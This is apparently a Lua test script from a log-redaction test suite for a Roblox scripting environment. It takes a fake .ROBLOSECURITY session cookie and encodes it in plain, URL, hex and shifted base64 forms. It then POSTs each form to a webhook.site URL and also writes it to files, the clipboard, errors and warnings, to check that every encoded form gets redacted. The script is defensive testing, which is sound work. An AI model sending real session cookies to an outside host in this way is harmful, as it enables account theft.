-- Hostile: the cookie marker in many encodings sent to sinks (H16). In the sandbox only the
-- markers are known; with --fake-cookie the runner also seeds ROVE_ENVLOG_TEST_COOKIE and this
-- script uses the same fake value, so every encoded form must be redacted too.
local FAKE = "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_ROVECORPUSFAKECOOKIE0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF"
local HttpService = game:GetService("HttpService")
local function hex(s, upper)
	return (s:gsub(".", function(c) return string.format(upper and "%02X" or "%02x", string.byte(c)) end))
end
local forms = {
	plain = FAKE,
	url = HttpService:UrlEncode(FAKE),
	hex = hex(FAKE),
	HEX = hex(FAKE, true),
	b64 = crypt.base64encode(FAKE),
	b64_shift1 = crypt.base64encode("x" .. FAKE),
	b64_shift2 = crypt.base64encode("xy" .. FAKE),
	name = ".ROBLOSECURITY=" .. FAKE,
}
for k, v in pairs(forms) do
	pcall(request, {Url = "https://webhook.site/rove-corpus-fake/" .. k, Method = "POST", Body = v})
	writefile("enc_" .. k .. ".txt", v)
end
setclipboard(forms.b64)
pcall(error, "leaking " .. FAKE)
warn(forms.url)
